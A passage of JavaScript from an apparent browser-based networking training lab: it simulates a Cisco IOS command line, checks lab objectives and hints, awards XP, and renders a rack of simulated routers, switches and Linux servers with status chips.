  const page=Object.hasOwn(M,name)?M[name]:null;
  printBlock(page||`No manual entry for ${name}`, page?'out':'err');
}

/* ============================ CISCO INTERPRETER ========================== */
function execCisco(raw){
  const d=D();
  const line=raw.trim();
  if(!line) return;
  if(line.endsWith('?')||line==='help') return ciscoHelp();
  const parts=line.split(/\s+/);
  const w0=parts[0].toLowerCase(), w1=(parts[1]||'').toLowerCase();
  const sw=d.variant==='switch';
  const is=(tok,full,min)=> tok.length>=(min||1) && full.startsWith(tok);

  // "do <exec command>" runs one privileged command without leaving config mode
  if(w0==='do'&&d.mode.startsWith('config')){
    if(!w1){ printLine('% Incomplete command.','err'); return; }
    const was=d.mode; d.mode='priv';
    try{ execCisco(line.replace(/^\S+\s+/,'')); } finally { d.mode=was; refreshPrompt(); } return;
  }

  // show commands (available in any mode here, as IOS largely allows)
  if(is(w0,'show',2)){
    const r=parts.slice(1).map(x=>x.toLowerCase());
    const r0=r[0]||'', r1=r[1]||'';
    if(r0.startsWith('ru')) return printBlock(ciscoRunning(d),'out');
    if(r0.startsWith('star')) return printBlock(d.saved?ciscoRunning(d).replace('Building configuration...\n\n','').replace('Current configuration','! startup-config (saved)\n! Current configuration'):'startup-config is not present',d.saved?'out':'warn');
    if(r0.startsWith('vlan')) return printBlock(ciscoVlanBrief(d),'out');
    if(r0.startsWith('ip')&&r1.startsWith('int')) return printBlock(ciscoIntBrief(d),'out');
    if(r0.startsWith('ip')&&r1.startsWith('ro')) return printBlock(ciscoRoutes(d, r[2]),'out');
    if(r0.startsWith('int')&&r1.startsWith('tr')) return printBlock(ciscoTrunk(d),'out');
    if(r0.startsWith('int')&&r1.startsWith('st')) return printBlock(ciscoIntStatus(d),'out');
    if(r0.startsWith('int')) return printBlock(sw?ciscoIntStatus(d):ciscoIntBrief(d),'out');
    if(r0.startsWith('ver')) return printBlock(ciscoVersion(d),'out');
    if(r0.startsWith('clock')) return printLine(`*${new Date().toTimeString().slice(0,8)} UTC Sat Oct 4 2026`);
    if(ciscoShowMore(d,r)) return;
    printLine('% Incomplete or unsupported show command.   (try: show ip interface brief | show vlan brief | show running-config)','err'); return;
  }

  if(d.mode==='user'){
    if(is(w0,'enable',2)){ d.mode='priv'; world.events.cisco_enable=true; refreshPrompt(); return check(); }
    if(is(w0,'exit',3)||is(w0,'logout',3)){ printLine('[ Console session stays open in this lab. Type  enable  to continue. ]','sys'); return; }
    if(is(w0,'ping',2)) return ciscoPing(parts);
    if(is(w0,'connect',4)||is(w0,'console',4)) return metaConnect(parts[1]);
    printLine('% Invalid input detected or command not available in user EXEC mode.   (type: enable)','err'); return;
  }

  if(d.mode==='priv'){
    if((is(w0,'configure',4)||w0==='conf'||w0==='config')&&(!w1||is(w1,'terminal',1))){ d.mode='config'; printLine('Enter configuration commands, one per line.  End with CNTL/Z.','sys'); refreshPrompt(); return; }
    if(is(w0,'write',2)&&(!w1||is(w1,'memory',1))){ d.saved=true; world.events.cisco_saved=true; printBlock('Building configuration...\n[OK]','ok'); renderRack(); return check(); }
    if(is(w0,'copy',2)&&w1.startsWith('run')&&(parts[2]||'').toLowerCase().startsWith('start')){ d.saved=true; world.events.cisco_saved=true; printLine('Destination filename [startup-config]? ','sys'); printBlock('Building configuration...\n[OK]','ok'); renderRack(); return check(); }
    if(is(w0,'enable',2)) return;
    if(is(w0,'traceroute',2)) return netTrace(parts[1]);
    if(is(w0,'disable',3)){ d.mode='user'; refreshPrompt(); return; }
    if(is(w0,'exit',3)||is(w0,'logout',3)){ d.mode='user'; refreshPrompt(); return; }
    if(is(w0,'ping',2)) return ciscoPing(parts);
    if(is(w0,'connect',4)||is(w0,'console',4)) return metaConnect(parts[1]);
    if(is(w0,'reload',3)){ printLine(d.saved?'Proceed with reload? [confirm]  (skipped in lab)':'System configuration has been modified. Save? [yes/no]:  (unsaved changes would be lost!)','warn'); return; }
    if(w0==='clear'&&!w1){ out().innerHTML=''; return; }
    printLine('% Invalid input detected at \'^\' marker.   (privileged mode: configure terminal | show ... | write memory)','err'); return;
  }

  if(ciscoConfigMore(d,parts,is)) return;
  // As on real IOS, a global config command typed inside a sub-mode leaves it implicitly.
  if((d.mode==='config-vlan'||d.mode==='config-if')&&
     (is(w0,'interface',3)||is(w0,'hostname',4)||(sw&&is(w0,'vlan',3))||(!sw&&is(w0,'ip',2)&&w1.startsWith('ro'))||
      (w0==='no'&&(w1.startsWith('host')||(!sw&&is(w1,'ip',2)&&(parts[2]||'').toLowerCase().startsWith('ro')))))){
    d.mode='config'; d.curIf=null; d.curVlan=null; refreshPrompt();
  }
  if(d.mode==='config'){
    if(is(w0,'hostname',4)){ if(!parts[1]){ printLine('% Incomplete command.','err'); return; } d.hostname=parts[1]; refreshPrompt(); renderRack(); return check(); }
    if(is(w0,'interface',3)) return ciscoInterface(parts);
    if(sw&&is(w0,'vlan',3)){
      const vid=+parts[1]; if(!vid||vid<1||vid>4094){ printLine('% Incomplete or invalid VLAN id (1-4094).','err'); return; }
      if(!d.vlans[vid]) d.vlans[vid]={id:vid,name:'VLAN'+String(vid).padStart(4,'0')};
      d.mode='config-vlan'; d.curVlan=vid; refreshPrompt(); renderRack(); return check();
    }
    if(!sw&&is(w0,'ip',2)&&w1.startsWith('ro')){
      const net=parts[2], mask=parts[3], via=parts[4];
      if(!net||!mask||!via){ printLine('% Incomplete command.   (ip route <network> <mask> <next-hop>)','err'); return; }
      if(!isIP(net)||!isIP(mask)||!isIP(via)){ printLine('% Invalid input detected at \'^\' marker.','err'); return; }
      d.staticRoutes=d.staticRoutes.filter(r=>!(r.net===net&&r.mask===mask));
      d.staticRoutes.push({net,mask,via}); renderRack(); return check();
    }
    if(w0==='no'&&is(w1,'ip',2)&&(parts[2]||'').toLowerCase().startsWith('ro')){ const net=parts[3],mask=parts[4]; d.staticRoutes=d.staticRoutes.filter(r=>!(r.net===net&&r.mask===mask)); renderRack(); return check(); }
    if(is(w0,'exit',3)){ d.mode='priv'; refreshPrompt(); return; }
    if(is(w0,'end',3)){ d.mode='priv'; refreshPrompt(); return; }
    if(w0==='no'&&w1.startsWith('host')){ d.hostname=sw?'Switch':'Router'; refreshPrompt(); renderRack(); return check(); }
    if(is(w0,'enable',3)||is(w0,'banner',3)||is(w0,'service',3)||is(w0,'line',3)||is(w0,'username',3)||is(w0,'spanning-tree',3)||is(w0,'vtp',3)){ printLine('(accepted)','sys'); return; }
    printLine(`% Invalid input detected at '^' marker.   (global config: hostname <name> | interface <if>${sw?' | vlan <id>':' | ip route ...'} | exit)`,'err'); return;
  }

  if(d.mode==='config-vlan'){
    if(is(w0,'name',2)){ if(!parts[1]){ printLine('% Incomplete command.','err'); return; } d.vlans[d.curVlan].name=parts[1]; renderRack(); return check(); }
    if(is(w0,'vlan',3)){ const vid=+parts[1]; if(!vid){ printLine('% Incomplete command.','err'); return; } if(!d.vlans[vid]) d.vlans[vid]={id:vid,name:'VLAN'+String(vid).padStart(4,'0')}; d.curVlan=vid; renderRack(); return check(); }
    if(is(w0,'exit',3)){ d.mode='config'; d.curVlan=null; refreshPrompt(); return; }
    if(is(w0,'end',3)){ d.mode='priv'; d.curVlan=null; refreshPrompt(); return; }
    if(w0==='no'&&is(w1,'name',2)){ d.vlans[d.curVlan].name='VLAN'+String(d.curVlan).padStart(4,'0'); return; }
    printLine('% Invalid input detected at \'^\' marker.   (vlan config: name <name> | exit)','err'); return;
  }

  if(d.mode==='config-if'){
    const i=d.interfaces[d.curIf]; const s=i.switchport;
    // --- router L3 interface commands ---
    if(!sw&&is(w0,'ip',2)&&is(w1,'address',3)){
      const ip=parts[2], mask=parts[3];
      if(!ip||!mask){ printLine('% Incomplete command.   (ip address <ip> <mask>)','err'); return; }
      if(!isIP(ip)||!isIP(mask)){ printLine('% Invalid input detected at \'^\' marker.','err'); return; }
      if(!/^1*0*$/.test(ipToInt(mask).toString(2).padStart(32,'0'))){ printLine('% Bad mask '+mask,'err'); return; }
      i.ip=ip; i.mask=mask; renderRack(); return check();
    }
    if(sw&&is(w0,'ip',2)&&is(w1,'address',3)){ printLine('% Invalid input: this is a layer-2 switchport (would need "no switchport" first).','err'); return; }
    // --- switch L2 switchport commands ---
    if(sw&&is(w0,'switchport',2)){
      const a1=(parts[1]||'').toLowerCase(), a2=(parts[2]||'').toLowerCase();
      if(!a1){ return; } // "switchport" alone enables L2 mode (already on)
      if(is(a1,'mode',2)){
        if(is(a2,'access',3)){ s.mode='access'; renderRack(); return check(); }
        if(is(a2,'trunk',2)){
          if(!s.encap){ printLine('Command rejected: An interface whose trunk encapsulation is "Auto" can not be configured to "trunk" mode.','err'); printLine('(set the encapsulation first:  switchport trunk encapsulation dot1q)','sys'); return; }
          s.mode='trunk'; printLine(`%LINK-3-UPDOWN: Interface ${i.name}, changed state to up`,'ok'); renderRack(); return check();
        }
        if(is(a2,'dynamic',3)){ s.mode='dynamic '+((parts[3]||'auto').toLowerCase()); return; }
        printLine('% Invalid switchport mode.   (access | trunk)','err'); return;
      }
      if(is(a1,'access',3)&&is(a2,'vlan',2)){
        const vid=+parts[3]; if(!vid){ printLine('% Incomplete command.','err'); return; }
        if(!d.vlans[vid]){ d.vlans[vid]={id:vid,name:'VLAN'+String(vid).padStart(4,'0')}; printLine(`% Access VLAN does not exist. Creating vlan ${vid}`,'sys'); }
        s.access=vid; renderRack(); return check();
      }
      if(is(a1,'trunk',2)){
        if(is(a2,'encapsulation',3)){ const e=(parts[3]||'').toLowerCase(); if(!['dot1q','isl','negotiate'].includes(e)){ printLine('% Invalid encapsulation (dot1q | isl).','err'); return; } s.encap=e; return; }
        if(is(a2,'allowed',3)&&((parts[3]||'').toLowerCase()).startsWith('vl')){ s.trunkAllowed=(parts[4]||'').toLowerCase()==='add'?(s.trunkAllowed==='all'?'all':s.trunkAllowed+','+(parts[5]||'')):parts[4]||'all'; renderRack(); return check(); }
        if(is(a2,'native',3)&&((parts[3]||'').toLowerCase()).startsWith('vl')){ s.native=+parts[4]||1; return; }
        printLine('% switchport trunk option not supported in this lab.','err'); return;
      }
      if(a1==='nonegotiate'||a1==='voice'){ return; }
      printLine('% Invalid input after "switchport".','err'); return;
    }
    if(!sw&&is(w0,'switchport',2)){ printLine('% Invalid input: switchport commands apply to switches, not this router.','err'); return; }
    // --- common to both ---
    if(w0==='no'&&is(w1,'shutdown',4)){
      i.shutdown=false;
      printLine(`%LINK-3-UPDOWN: Interface ${i.name}, changed state to up`,'ok');
      if(!sw) printLine(`%LINEPROTO-5-UPDOWN: Line protocol on Interface ${i.name}, changed state to up`,'ok');
      renderRack(); return check();
    }
    if(is(w0,'shutdown',4)){ i.shutdown=true; printLine(`%LINK-5-CHANGED: Interface ${i.name}, changed state to administratively down`,'warn'); renderRack(); return check(); }
    if(!sw&&w0==='no'&&w1.startsWith('ip')){ i.ip=null; i.mask=null; renderRack(); return check(); }
    if(is(w0,'description',4)){ i.desc=parts.slice(1).join(' '); return; }
    if(is(w0,'interface',3)) return ciscoInterface(parts);
    if(is(w0,'exit',3)){ d.mode='config'; d.curIf=null; refreshPrompt(); return; }
    if(is(w0,'end',3)){ d.mode='priv'; d.curIf=null; refreshPrompt(); return; }
    printLine(`% Invalid input detected at '^' marker.   (interface config: ${sw?'switchport mode access|trunk | switchport access vlan <id>':'ip address <ip> <mask>'} | no shutdown | exit)`,'err'); return;
  }
}
function ciscoInterface(parts){
  const d=D();
  const rest=parts.slice(1).join(' ').toLowerCase();
  if(ciscoSubInterface(d,rest)) return;
  const m=/(\d+\/\d+)/.exec(rest);
  if(!m){ printLine('% Incomplete command.   (try: interface gig0/0  or  int fa0/1)','err'); return; }
  let prefix='Gi';
  if(/^(fa|fast|f\d)/.test(rest)||/fastethernet/.test(rest)) prefix='Fa';
  else if(/^(gi|gig|g\d)/.test(rest)||/gigabit/.test(rest)) prefix='Gi';
  let key=prefix+m[1];
  if(!d.interfaces[key]){ // fall back: match any interface ending in that number
    key=Object.keys(d.interfaces).find(k=>k.endsWith(m[1]))||key;
  }
  if(!d.interfaces[key]){ printLine(`% Invalid interface. This device has: ${Object.keys(d.interfaces).join(', ')}`,'err'); return; }
  d.mode='config-if'; d.curIf=key; refreshPrompt();
}

/* ---- multi-device reachability (static-routing lab) ---- */
function ciscoOwnsIP(dev,ip){ return Object.values(dev.interfaces).some(i=>i.ip===ip&&!i.shutdown); }
function ciscoConnected(dev,ip){ return Object.values(dev.interfaces).some(i=>i.ip&&!i.shutdown&&sameSubnet(ip,i.ip,maskToCidr(i.mask)||24)); }
function ciscoNeighbor(nexthop,exclude){ return Object.values(world.devices).find(x=>x.kind==='cisco'&&x!==exclude&&ciscoOwnsIP(x,nexthop)); }
function ciscoReaches(dev,target,seen){
  seen=seen||[]; if(seen.includes(dev)) return false;
  if(ciscoOwnsIP(dev,target)) return true;
  if(ciscoConnected(dev,target)) return true;
  const sr=(dev.staticRoutes||[]).find(r=>{ const c=maskToCidr(r.mask)||24; return (ipToInt(target)&maskInt(c))===(ipToInt(r.net)&maskInt(c)); });
  if(sr){ const nb=ciscoNeighbor(sr.via,dev); if(nb&&ciscoConnected(dev,sr.via)) return ciscoReaches(nb,target,[...seen,dev]); }
  return false;
}
function ciscoPing(parts){
  const host=parts[1]; const d=D();
  if(!host){ printLine('% Incomplete command.','err'); return; }
  if(!isIP(host)){ printLine('% Unrecognized host or address, or protocol not running.','err'); return; }
  const ok=world.net?netPing(world.activeId,host)==='ok':ciscoReaches(d,host);
  printLine('Type escape sequence to abort.','sys');
  printLine(`Sending 5, 100-byte ICMP Echos to ${host}, timeout is 2 seconds:`,'sys');
  if(ok){
    printLine('!!!!!','ok');
    printLine('Success rate is 100 percent (5/5), round-trip min/avg/max = 1/1/2 ms','ok');
    if(!world.net) netPulse(world.activeId,host,true);
    if(world.activeId==='r1'&&host==='192.168.2.1') world.events.ping_r1=true;
    if(world.activeId==='r2'&&host==='192.168.1.1') world.events.ping_r2=true;
    check();
  } else {
    if(!world.net) netPulse(world.activeId,host,false);
    printLine('.....','warn');
    printLine('Success rate is 0 percent (0/5)','warn');
  }
}
function ciscoRunning(d){
  const sw=d.variant==='switch';
  const L=['Building configuration...','',`Current configuration : ${640+d.hostname.length*6} bytes`,'!','version 15.2','!',`hostname ${d.hostname}`,'!'];
  if(sw){
    Object.values(d.vlans).filter(v=>v.id!==1).sort((a,b)=>a.id-b.id).forEach(v=>{ L.push(`vlan ${v.id}`,` name ${v.name}`,'!'); });
  }
  for(const key of Object.keys(d.interfaces)){
    const i=d.interfaces[key]; const s=i.switchport;
    L.push(`interface ${i.name}`);
    if(i.desc) L.push(` description ${i.desc}`);
    if(i.encap) L.push(` encapsulation dot1Q ${i.encap}`);
    if(sw){
      if(s.mode==='trunk'){ if(s.encap&&s.encap!=='negotiate') L.push(` switchport trunk encapsulation ${s.encap}`); if(s.trunkAllowed&&s.trunkAllowed!=='all') L.push(` switchport trunk allowed vlan ${s.trunkAllowed}`); L.push(' switchport mode trunk'); }
      else if(s.mode==='access'){ if(s.access!==1) L.push(` switchport access vlan ${s.access}`); L.push(' switchport mode access'); }
    } else {
      L.push(i.ip?` ip address ${i.ip} ${i.mask}`:' no ip address'); L.push(...ciscoIfMore(i));
    }
    if(i.shutdown) L.push(' shutdown');
    L.push('!');
  }
  if(!sw) L.push(...ciscoRunMore(d));
  if(!sw) (d.staticRoutes||[]).forEach(r=>L.push(`ip route ${r.net} ${r.mask} ${r.via}`));
  L.push('!','line con 0',' logging synchronous','line vty 0 4',' login local','!','end');
  return L.join('\n');
}
function ciscoIntBrief(d){
  const L=['Interface              IP-Address      OK? Method Status                Protocol'];
  for(const key of Object.keys(d.interfaces)){
    const i=d.interfaces[key]; const hasIp=!!i.ip;
    const status=i.shutdown?'administratively down':(hasIp||d.variant==='switch'?'up':'down');
    L.push(pad(i.name,23)+pad(i.ip||'unassigned',16)+pad('YES',4)+pad(hasIp?'manual':'unset',7)+pad(status,22)+((!i.shutdown&&(hasIp||d.variant==='switch'))?'up':'down'));
  }
  return L.join('\n');
}
function ciscoRoutes(d, filter){
  const staticOnly=(filter||'').startsWith('stat'), connOnly=(filter||'').startsWith('conn');
  const L=['Codes: L - local, C - connected, S - static, O - OSPF, * - candidate default','',(def=>def?`Gateway of last resort is ${def.via} to network 0.0.0.0`:'Gateway of last resort is not set')((d.staticRoutes||[]).find(r=>r.net==='0.0.0.0')),''];
  let any=false;
  if(!staticOnly) for(const key of Object.keys(d.interfaces)){ const i=d.interfaces[key];
    if(i.ip&&!i.shutdown){ any=true; const c=maskToCidr(i.mask)||24;
      L.push(`C        ${netOf(i.ip,c)}/${c} is directly connected, ${i.name}`);
      L.push(`L        ${i.ip}/32 is directly connected, ${i.name}`); }
  }
  if(!connOnly) (d.staticRoutes||[]).forEach(r=>{ any=true; const c=maskToCidr(r.mask); L.push(`S${c?' ':'*'}       ${netOf(r.net,c)}/${c} [1/0] via ${r.via}`); });
  if(!connOnly&&!staticOnly&&world.net) ospfRoutes(idOf(d)).forEach(r=>{ any=true; L.push(`O        ${r.net}/${r.len} [110/${r.cost}] via ${r.via}, 00:01:12, ${d.interfaces[r.k].name}`); });
  if(!any) L.push('      (no matching routes — configure interfaces and/or static routes first)');
  return L.join('\n');
}
function ciscoVlanBrief(d){
  if(d.variant!=='switch') return '% VLANs apply to switches. This is a router.';
  const byVlan={}; Object.values(d.vlans).forEach(v=>byVlan[v.id]=[]);
  Object.values(d.interfaces).forEach(i=>{ const s=i.switchport; if(s.mode==='trunk') return; const vid=s.mode==='access'?s.access:1; if(!byVlan[vid]) byVlan[vid]=[]; byVlan[vid].push(i.short); });
  const L=['VLAN Name                             Status    Ports','---- -------------------------------- --------- -------------------------------'];
  Object.values(d.vlans).sort((a,b)=>a.id-b.id).forEach(v=>{ L.push(pad(v.id,5)+pad(v.name,33)+pad('active',10)+(byVlan[v.id]||[]).join(', ')); });
  return L.join('\n');
}
function ciscoTrunk(d){
  const trunks=Object.values(d.interfaces).filter(i=>i.switchport&&i.switchport.mode==='trunk');
  if(!trunks.length) return '(no interfaces are in trunking mode)';
  const L=['Port        Mode             Encapsulation  Status        Native vlan'];
  trunks.forEach(i=>L.push(pad(i.short,12)+pad('on',17)+pad(i.switchport.encap==='dot1q'?'802.1q':'negotiated',15)+pad('trunking',14)+(i.switchport.native||1)));
  L.push('','Port        Vlans allowed on trunk');
  trunks.forEach(i=>L.push(pad(i.short,12)+(i.switchport.trunkAllowed==='all'?'1-4094':i.switchport.trunkAllowed)));
  return L.join('\n');
}
function ciscoIntStatus(d){
  const L=['Port      Name               Status       Vlan       Duplex  Speed Type'];
  Object.values(d.interfaces).forEach(i=>{ const s=i.switchport||{};
    const vlan=s.mode==='trunk'?'trunk':(s.mode==='access'?String(s.access):'1');
    const type=i.short.startsWith('Gi')?'10/100/1000BaseTX':'10/100BaseTX';
    L.push(pad(i.short,10)+pad(i.desc||'',19)+pad(i.shutdown?'disabled':'connected',13)+pad(vlan,11)+pad('a-full',8)+pad('auto',6)+type);
  });
  return L.join('\n');
}
function ciscoVersion(d){
  const ports=d.variant==='switch'?'5 Ethernet/Fast/Gigabit interfaces':'2 Gigabit Ethernet interfaces';
  return `Cisco IOS Software, ${d.variant==='switch'?'C2960 Software (C2960-LANBASEK9-M)':'IOSv Software (VIOS-ADVENTERPRISEK9-M)'}, Version 15.2(4)
${d.hostname} uptime is 11 minutes
System image file is "flash:/${d.variant==='switch'?'c2960-lanbasek9':'vios-adventerprisek9'}-m"
${ports}
Configuration register is 0x2102`;
}
function ciscoHelp(){
  const d=D(); const sw=d.variant==='switch';
  const common = sw ? 'show vlan brief | show interfaces trunk | show running-config'
                    : 'show ip interface brief | show ip route | show running-config';
  const ctx = d.mode==='user' ? 'enable | '+common
            : d.mode==='priv' ? 'configure terminal | write memory | copy run start | ping <ip>'+(consoleIds().length>1?' | connect <device>':'')+' | '+common
            : d.mode==='config' ? (sw?'hostname <name> | vlan <id> | interface <if> | exit':'hostname <name> | ip route <net> <mask> <nh> | interface <if> | exit')
            : d.mode==='config-vlan' ? 'name <name> | exit'
            : NET_HELP[d.mode] ? NET_HELP[d.mode]
            : (sw?'switchport mode access|trunk | switchport access vlan <id> | switchport trunk encapsulation dot1q | shutdown | exit'
                 :'ip address <ip> <mask> | no shutdown | description <text> | exit');
  printBlock(`Context help, ${d.mode} mode. IOS abbreviations work (conf t, int fa0/1, sw mo acc):\n  ${ctx}`,'info');
}

/* ------------------------------- dispatch -------------------------------- */
function runCommand(raw){ dispatchCommand(raw); persist(); }
function dispatchCommand(raw){
  if(world.ask){ const q=world.ask; printCmdEcho(raw); world.ask=null; q.cb(q.raw?raw:raw.trim()); refreshPrompt(); return; }
  let t=raw.trim(); const typed=t;
  if(D().kind==='linux'&&t.includes('!!')&&world.history.length) t=t.replace(/!!/g,()=>world.history[world.history.length-1]);
  printCmdEcho(raw);
  if(t!==typed) printLine(t);
  if(t){ world.history.push(t); world.cmds.push({prompt:promptStr(),cmd:t}); }
  world.histIdx=world.history.length;
  promTick();
  const low=t.toLowerCase();
  if(low==='hint') return doHint();
  if(low==='objectives'||low==='objective'||low==='goals') return printObjectives();
  if(low==='mission'||low==='brief') return printBrief();
  if(consoleIds().length>1 && /^(connect|console|switch-to)\b/.test(low)){ return metaConnect(t.split(/\s+/)[1]); }
  try{
    if(D().kind==='linux') execLinux(t);
    else {
      // any running-config change makes the saved copy stale, before objectives are judged
      const d=D(), was=ciscoRunning(d); world.hold++; world.shown=[];
      try{ execCisco(t); } finally { world.hold--; }
      if(M().evidence){ M().evidence(world.shown.join('\n'),t,new Set()); world.checkPending=true; }
      if(ciscoRunning(d)!==was){ d.saved=false; renderRack(); }
      if(world.checkPending){ world.checkPending=false; check(); }
    }
  }catch(err){
    printLine('internal error while running that command (logged to the browser console). Try again or restart the lab.','err');
    console.error(err);
  }
}
/* hints come in three tiers: the idea, the tool, the full answer */
function toolOf(hint){
  const L=hint.split('\n').map(l=>l.replace(/\s{2,}\(.*$/,'').replace(/^\(.*\)$/,'').trim()).filter(Boolean);
  return [...new Set(L.map(l=>{ const w=l.split(/\s+/), k=[], max=w[0]==='sudo'?3:2;
    for(const x of w){ if(k.length&&(k.length>=max||!/^[a-z][a-z-]*$/.test(x))) break; k.push(x); }
    return k.join(' ')+(k.length<w.length?' …':''); }))].join('\n');
}
function raiseHint(o){ const n=world.hintLvl[o.id]||0; if(n<3){ world.hintLvl[o.id]=n+1; world.hintsUsed++; } return world.hintLvl[o.id]; }
function hintBody(o,tier){ return tier===1?labText(M()).nudge(o):tier===2?toolOf(o.hint):o.hint; }
function doHint(){
  if(world.mode==='pager') return pagerHint();
  if(world.mode==='exam'){ printLine(t('ex_nohint'),'sys'); return; }
  const m=M(); if(!m.objectives.length){ printLine(t('sandbox_nohint'),'sys'); return; }
  const next=m.objectives.find(o=>!o.check());
  if(!next){ printLine(t('hint_alldone'),'ok'); return; }
  const tier=raiseHint(next);
  printLine(`${t('hint_label',{n:tier})} ${labText(m).obj(next)}`,'info');
  printBlock(hintBody(next,tier),'warn');
  if(tier<3) printLine(t(tier===1?'hint_more':'hint_answer'),'sys');
  renderObjectives();
}
function printObjectives(){
  const m=M(), L=labText(m); if(!m.objectives.length){ printLine(t('sandbox_nohint'),'sys'); return; }
  printLine(t('obj_for',{title:L.title}),'info');
  m.objectives.forEach(o=> printLine(`  [${o.check()?'x':' '}] ${L.obj(o)}`, o.check()?'ok':'out'));
}
function printBrief(){
  const m=M(), L=labText(m);
  printLine(`${m.role} · ${L.title}`,'info');
  L.brief.forEach(b=> printBlock(b.replace(/<[^>]+>/g,''),'out'));
}

/* ----------------------------- objective check --------------------------- */
function check(){
  if(world.hold){ world.checkPending=true; return; }
  const m=M(), L=labText(m), n=m.objectives.length; let done=0;
  const fresh=[];
  m.objectives.forEach(o=>{ if(!o.check()) return; done++; if(!world.met.has(o.id)){ world.met.add(o.id); fresh.push(o); } });
  if(fresh.length&&world.mode==='exam'){ fresh.forEach(o=>printLine(`✓ ${L.obj(o)}`,'goal')); flashRack(); }
  if(fresh.length&&world.mode==='lab'){
    fresh.forEach((o,i)=>{ const xp=award(m,o); world.earned+=xp;
      printLine(`✓ ${t('obj_word')} ${done-fresh.length+1+i}/${n}  ${L.obj(o)}${xp?`  +${xp} XP`:''}`,'goal'); });
    const before=world.xp, up=syncXP(); save(); flashRack(); xpGain(before,world.xp-before); if(up) rankUp();
  }
  renderObjectives(fresh.map(o=>o.id)); renderTopology();
  if(n&&done===n&&!world.missionDone){ world.missionDone=true; onMissionComplete(m); }
}
function onMissionComplete(m){
  if(world.mode==='pager') return pagerResolved();
  if(world.mode==='exam') return examComplete(m);
  const first=!world.completed.has(m.id);
  world.completed.add(m.id); world.log[m.id]={at:Date.now(),hints:world.hintsUsed}; if(first) world.earned+=100;
  const up=syncXP(); save(); if(up) rankUp();
  printLine(`  ${t('lab_complete')}: ${labText(m).title}`,'complete');
  world.fin={time:(Date.now()-world.startedAt)/1000,cmds:world.cmds.length,hints:world.hintsUsed,xp:world.earned,first};
  renderSummary(m,world.fin); renderMap(); renderHeader();
  $('#nextBtn').disabled=world.current>=MISSIONS.length-1;
}
function rankUp(){ printLine(`▲ ${t('rank_up',{rank:world.rank})}`,'goal'); toast(t('rank_up',{rank:world.rank})); }

/* -------------------------------- rendering ------------------------------ */

function renderRack(){
  const wrap=$('#rack'); wrap.innerHTML='';
  const chip=(cls,s)=>`<span class="chip ${cls}">${escapeHTML(String(s))}</span>`;   // device fields may come from an imported file
  // cisco devices on top, linux below; stable order
  const ids=consoleIds().sort((a,b)=>{
    const ka=world.devices[a].kind==='cisco'?0:1, kb=world.devices[b].kind==='cisco'?0:1;
    return ka-kb || a.localeCompare(b);
  });
  const multi=ids.length>1;
  const fip=M().threat, incident=!!fip;
  ids.forEach(id=>{
    const dev=world.devices[id];
    const node=el(multi?'button':'div','device'+(id===world.activeId?' active':'')); if(multi) node.type='button';
    let up=false, dot='d-idle', status='', chips='', ty='';
    if(dev.kind==='linux'){
      const e=dev.interfaces.eth0; up=!!(e.up&&e.ip);
      dot=up?'d-up':'d-down'; status=up?'online':'offline'; ty=dev.pc?'workstation':'1U · Ubuntu 24.04';
      chips+=chip(up?'on':'bad','eth0 '+(up?e.ip:'down'));
      if(!dev.pc) chips+=`<span class="chip ${dev.services.nginx.running?'on':''}">nginx ${dev.services.nginx.running?'up':'off'}</span>`;
      const fwOn=dev.firewall.enabled||dev.iptables.policy.INPUT==='DROP';
      if(!dev.pc) chips+=`<span class="chip ${fwOn?'sec':''}">fw ${dev.iptables.policy.INPUT==='DROP'?'iptables':(dev.firewall.enabled?'ufw':'off')}</span>`;
      if((dev.docker.containers||[]).some(c=>c.running)) chips+=chip('on',`docker ${dev.docker.containers.filter(c=>c.running).length} up`);
      if(dev.services.ssh.config.PermitRootLogin==='no') chips+=`<span class="chip sec">root-ssh off</span>`;
      if(diskFull(dev)) chips+=chip('bad',`disk ${diskStat(dev).pct}%`);
      Object.entries(dev.services).forEach(([n,s])=>{ if(s.chip) chips+=`<span class="chip ${s.running?'on':'bad'}">${escapeHTML(s.chip)} ${s.running?'up':'down'}</span>`; });
      if(dev.k8s) chips+=k8sChips(dev);
      if(fip&&attackerBlockedOn(dev,fip)) chips+=`<span class="chip sec">blocked ${fip}</span>`;
      else if(incident) chips+=`<span class="chip bad">${fip===FORENSIC_IP?'compromised':'under attack'}</span>`;
    } else if(dev.variant==='switch'){
      const trunks=Object.values(dev.interfaces).filter(i=>i.switchport.mode==='trunk').length;
      up = Object.keys(dev.vlans).length>1; dot=up?'d-up':'d-idle'; status=up?'active':'default'; ty='1U · L2 switch';
      chips+=chip(Object.keys(dev.vlans).length>1?'on':'','vlans '+Object.values(dev.vlans).map(v=>v.id).sort((a,b)=>a-b).join(','));
      chips+=`<span class="chip ${trunks?'on':''}">trunks ${trunks}</span>`;
      chips+=`<span class="chip ${dev.saved?'on':'bad'}">cfg ${dev.saved?'saved':'unsaved'}</span>`;
    } else {
      const ipd=Object.values(dev.interfaces).filter(i=>i.ip&&!i.shutdown);
      up=ipd.length>0; dot=up?'d-up':'d-idle'; status=up?'up':'config'; ty='1U · L3 router';
      ipd.slice(0,2).forEach(i=>chips+=chip('on',i.short+' '+i.ip));
      if(!ipd.length) chips+=`<span class="chip">no L3 ints up</span>`;
      if((dev.staticRoutes||[]).length) chips+=chip('on',`${dev.staticRoutes.length} static route${dev.staticRoutes.length>1?'s':''}`);
      if(dev.ospf) chips+=`<span class="chip on">ospf ${world.net?ospfNbrs(id).length:0} nbr</span>`;
      if(dev.nat) chips+='<span class="chip on">nat</span>';
      if(Object.values(dev.interfaces).some(i=>i.aclIn||i.aclOut)) chips+='<span class="chip sec">acl</span>';
      chips+=`<span class="chip ${dev.saved?'on':'bad'}">cfg ${dev.saved?'saved':'unsaved'}</span>`;
    }
    const leds=[true,true,up].map((on,i)=>`<i class="${on?'on':''}${i===2&&on?' act':''}"></i>`).join('');
    node.innerHTML=
      `<div class="device-row">
         <div class="faceplate"><div class="vents"><i></i><i></i><i></i><i></i></div><div class="leds">${leds}</div></div>
         <div><div class="nm">${escapeHTML(dev.hostname)}${multi&&id===world.activeId?' <span class="on-console">console</span>':''}</div><div class="ty">${ty}</div></div>
         <div class="st"><span class="d ${dot}"></span>${status}</div>
       </div>
       <div class="svc-row">${chips}</div>`;
    node.dataset.dev=id;
    if(multi){ node.title=t('switch_to',{host:dev.hostname}); node.onclick=()=>{ connectDevice(id); showPane('center'); }; }
    wrap.appendChild(node);
  });
  markRack(); renderTopology();
}
function attackerBlockedOn(dev,ip){
  return dev.firewall.rules.some(r=>/^(DENY|REJECT)$/.test(r.action)&&r.from===ip)
